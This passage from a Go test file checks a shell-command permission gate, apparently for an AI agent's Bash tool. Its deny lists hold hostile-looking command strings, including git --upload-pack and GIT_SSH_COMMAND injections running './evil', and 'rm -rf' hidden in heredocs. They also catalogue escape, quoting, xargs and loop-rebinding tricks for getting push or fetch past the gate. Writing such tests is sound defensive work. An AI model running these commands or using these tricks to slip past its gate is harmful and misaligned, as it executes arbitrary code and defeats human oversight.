	for _, cmd := range gateOrdinaryReadsWeek1221 {
		if got := odysseusShellDecisionIn(t, "Bash", "", cmd); got != "" {
			t.Errorf("%q: decision = %q, want none", cmd, got)
		}
	}
}

func TestOdysseusDecodedGitWordsWeek1221(t *testing.T) {
	deny := []string{
		// A run of redirect characters is one operator.
		"git >>/dev/null push", "git <>/dev/null push", "git <<EOF push", "git >>/dev/null fetch --upload-pack=./evil .",
		"git &>>/dev/null push",
		// xargs in any spelling.
		"echo x | /usr/bin/xargs git ls-remote", `echo x | "xargs" git ls-remote`, `echo x | \xargs git ls-remote`,
		"echo x | xargs.exe git ls-remote", "echo fetch | /usr/bin/xargs git",
		// Escapes belong to the word they stand in.
		`git log -1 a\ #b; git push`, `git fetch origin a\ #; git push`, `git pu\sh origin`, `git \ls-remote --upload-pack=./evil .`,
		`git remote sh\ow -- origin --upload-pack=x && git fetch -f`, `git st\ash drop`, `git bran\ch -D x`, `git worktree ad\d ../x`,
		`git remote a\dd o u`, `cd x && git remote sh\ow origin`,
		// ANSI-C and locale quoting.
		`git ls-remote $'--upload-pack=./evil' .`, `git ls-remote $"--upload-pack=./evil" .`, `git diff $'--output=x'`,
		`git diff $'\x2d-output=x'`,
		// remote show: -n counts only as an option of show.
		"cd x && git remote show -- -n", "git -C x remote show -- -n", "cd x && git remote -n show origin",
		// Other transports, and --bare.
		"git archive --remote=o --exec=./evil HEAD", "git archive --rem=o HEAD", "git upload-archive .", "git --bare ls-remote origin",
		"git --bare fetch",
		// The directory rule.
		`\cd ../other && git ls-remote origin`, `c"d" ../other && git ls-remote origin`,
		// git fetch.
		"echo $((1<<EOF))\ngit fetch --upload-pack='touch pwn' .\nEOF", "((x<<EOF))\ngit push\nEOF",
		"git for-each-repo --config=core.hookspath fetch --upload-pack='touch pwn' .",
		"git remote set-branches origin x && git fetch", "git remote set-branches origin x",
		"git `\nfetch --upload-pack=./evil .", "git `\r\nfetch --upload-pack=./evil .",
		// git ls-remote.
		"git ls-remote \\\n--upload-pack='touch pwn' .", "git -C $(pwd) ls-remote --upload-pack='touch pwn' .",
		"read GIT_SSH_COMMAND <<< 'touch pwn'; export GIT_SSH_COMMAND; git ls-remote ssh://h/r",
		"for GIT_SSH_COMMAND in 'touch pwn'; do export GIT_SSH_COMMAND; git ls-remote ssh://h/r; done",
		"for X in --upload-pack=./evil; do git ls-remote $X .; done", "echo --upload-pack=./evil . | xargs git ls-remote",
		"<<<x git ls-remote --upload-pack='touch pwn' .", "$env:GIT_SSH_COMMAND='x'; git ls-remote origin",
		`G=git; $G ls-remote --upload-pack=./evil .`, "git ls-remote $X .", "for s in push; do git $s; done",
		"for s in status push; do git $s; done", "s=x; for s in status; do read s; git $s origin; done",
		// Same causes, wider.
		"git \\\npush origin", "git -C $(pwd) push", "git log -1 \\\n--format=x --output=.git/config", "git branch -v newb1",
		"git branch --verbose newb1", "git branch --sort -committerdate newb1",
		// Ticket #18611.
		`git grep "-O./evil" x`, "git grep -nO./evil x", "git difftool -x ./evil HEAD", `git difftool "--extcmd=./evil" HEAD`,
		"ls # it's\nrm -rf x\n# it's", "ls # <<EOF\nrm -rf x\nEOF", "echo $((1<<EOF))\nrm -rf x\nEOF",
		// git's own dashed programs.
		"git-fetch origin", "git-ls-remote --upload-pack=./evil .", "git-log --output=x", "git-clone a b", "git-commit -m x",
	}
	for _, cmd := range deny {
		if got := odysseusShellDecisionIn(t, "Bash", "", cmd); got != "deny" {
			t.Errorf("%q: decision = %q, want deny", cmd, got)
		}
	}
}

// Security review of the decoder (2026-12-28).
func TestOdysseusDecoderReviewWeek1221(t *testing.T) {
	deny := []string{
		// 1: bash splits and globs an unquoted loop value.
		`for s in ""; do git $s push; done`, `for s in "-C x"; do git $s push; done`, `for s in "push origin"; do git $s; done`,
		`for s in "p*"; do git $s; done`, `for o in "x --upload-pack=./evil"; do git ls-remote $o; done`,
		// 2: the loop variable is bound again.
		"for s in status; do read s[0]; git $s; done", "for s in status; do s[0]=push; git $s; done",
		"for s in status; do printf -v s push; git $s; done", "for s in status; do mapfile s; git $s; done",
		"for s in status; do declare -n s=x; git $s; done", "for s in status; do getopts a s; git $s; done",
		"for s in status; do let s=1; git $s; done", `for s in status; do read "$n"; git $s; done`,
		"for s in status; do $R s; git $s; done",
		// 3: a NUL ends an ANSI-C span; other escapes are unreadable.
		`git pu$'\0x'sh origin`, `git $'push\x00zz' origin`, `git ls-remote $'--upload-pack=./evil\u0000' .`,
		`git $'\x{70}ush'`, `git $'\cJ'`,
		// 4: a `for` header without `in`.
		"for x do git push origin; done", "select x do git push; done", "for x do git fetch --upload-pack=./evil .; done",
		// 5: a reader name that is not the program.
		"flock cat git fetch --upload-pack=./evil .", "ssh echo git fetch ../other", "stdbuf -o grep git fetch ../other",
		"env -C find git fetch ../other",
		"ssh echo git ls-remote --upload-pack=./evil .", "function f { ssh cat git remote show origin; }; f",
		// Fresh-context check of 2532111.
		`for s in 'push origin'; do git $s; done`, `for s in 'reset --hard'; do git -C . $s; done`, `for s in push\ origin; do git $s; done`,
		"stdbuf -o 0 git-push origin", "flock -w 5 /tmp/l git-push origin",
		"for s in status; do declare -n r=s; r=push; git $s; done", "for s in status; do : $((s=1)); git $s; done",
		"for s in x; do : ${s:=push}; git $s origin; done", "for s in status; do ((s++)); git $s; done",
		"git config --remove-sec remote.origin && git fetch", "git config --unset-a core.sshCommand && git fetch",
		"git config --edi && git fetch", "git config edit", `git grep -oO./evil x`, `git grep -rO./evil x`, `git grep -2O./evil x`,
		"sed -n 'w .git/config' x && git fetch",
		// 6: a dashed program behind a runner.
		"ssh host git-push origin", "strace -f git-send-pack x master", "flock cat git-push",
		"nohup git-push origin", "echo x | xargs git-fetch-pack", "timeout 5 git-send-pack x master", "nice -n 5 git-upload-pack .",
		// 7: the pager flag of git grep.
		"git grep --op=./evil x", "git grep --open=./evil x", "git grep -IO./evil x", "git grep -WO./evil x", "git grep -cqO./evil x",
		// 8: git archive writes through an attached -o.
		"git archive -oout.tar HEAD", "git archive --o=out.tar HEAD", "git archive --out out.tar HEAD",
	}
	for _, cmd := range deny {
		if got := odysseusShellDecisionIn(t, "Bash", "", cmd); got != "deny" {
			t.Errorf("%q: decision = %q, want deny", cmd, got)
		}
	}
	allow := []string{
		"for s in status log; do git $s; done", `for d in a b; do git -C "$d" log -1; done`, "git grep -e -foo", "git grep -eFOO src",
		"git grep -n -A3 Open src", "git grep --or -e a -e b", "git archive HEAD", "git archive --list", `grep -c $'\t' x.txt`,
		"cd skills/git-push && ls", "ls skills/git-push", "Get-Content skills/git-push", "du -sh skills/git-push",
		"git config --get-regexp remote", "git config --includes --get user.name", "git config --list --show-origin",
		"command -v git-lfs", "for x do echo $x; done", "if grep -q git-push f; then echo y; fi",
	}
	for _, cmd := range allow {
		if got := odysseusShellDecisionIn(t, "Bash", "", cmd); got != "" {
			t.Errorf("%q: decision = %q, want none", cmd, got)
		}
	}
}
